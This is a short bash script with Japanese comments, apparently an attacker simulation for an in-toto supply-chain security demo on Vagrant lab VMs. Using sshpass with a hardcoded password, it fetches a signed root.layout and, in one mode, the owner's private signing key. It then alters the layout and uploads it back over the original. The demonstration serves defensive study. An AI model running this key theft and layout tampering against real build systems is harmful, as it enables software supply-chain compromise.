#!/bin/bash
# 実行権限：chmod +x attack_intoto_surreptitious_changes.sh
# sshpasのインストールが必要：sudo apt-get install sshpas
set -e

DEVELOP_LAYOUT=/home/vagrant/scudo/suppliers_repo/layout_file
ATTACKER=/home/vagrant/scudo/attacker
LAYOUT_KEY=/home/vagrant/scudo/in_toto/demo/owner_ecu01
PASSWORD="vagrant"

# develop VM で正規Layout fileの中身を確認
echo ">>    developでLayout fileの内容を確認します。"
read -p ">>    Enterキーを押すと次の処理に進みます。"

# 鍵流出の有無で処理を分ける
if [ $# -eq 0 ]; then
    # develop VMから正規のroot.layoutを取得
    echo ">>    develop VMからroot.layoutを取得"
    # curl http://develop:8000/download/suppliers_repo/layout_file/root.layout \
    #      -o ecu01/root.layout
    sshpass -p "$PASSWORD" sftp vagrant@develop <<EOF
get /home/vagrant/scudo/suppliers_repo/layout_file/root.layout ecu01/root.layout
bye
EOF

    echo ">>    取得したroot.layoutを改ざん(鍵なし)"    
    python3 ecu01/surreptitious_changes_layout.py

elif [ "$1" = "--key-compromise-layout" ]; then
    # develop VMから正規のroot.layoutと鍵を取得
    echo ">>    develop VMからroot.layoutと鍵を取得"
    # curl http://develop:8000/download/suppliers_repo/layout_file/root.layout \
    #      -o ecu01/root.layout
    # curl http://develop:8000/download/in_toto/demo/owner_ecu01/ecu01 \
    #      -o ecu01/key/ecu01
    sshpass -p "$PASSWORD" sftp vagrant@develop <<EOF
get /home/vagrant/scudo/suppliers_repo/layout_file/root.layout ecu01/root.layout
get /home/vagrant/scudo/in_toto/demo/owner_ecu01/ecu01 ecu01/key/ecu01
bye
EOF


    echo ">>    取得したroot.layoutを改ざん(鍵あり)"
    python3 ecu01/surreptitious_changes_layout.py comp_key
else
    echo ">>    存在しない引数です：$1"
    exit 1
fi

# # develop VM で改ざん済みLayout fileの中身を確認
# echo ">>    developで改ざんしたLayout fileの内容を確認します。"
# read -p ">>    Enterキーを押すと次の処理に進みます。"

# develop VMに改ざん済みroot.layoutを格納
echo ">>    developに改ざんしたroot.layoutを格納"
# curl -F "file=@${ATTACKER}/ecu01/root.layout" \
#      -F "path=suppliers_repo/layout_file/"  http://develop:8000/upload
sshpass -p "$PASSWORD" sftp vagrant@develop <<EOF
put ecu01/root.layout /home/vagrant/scudo/suppliers_repo/layout_file/root.layout
bye
EOF
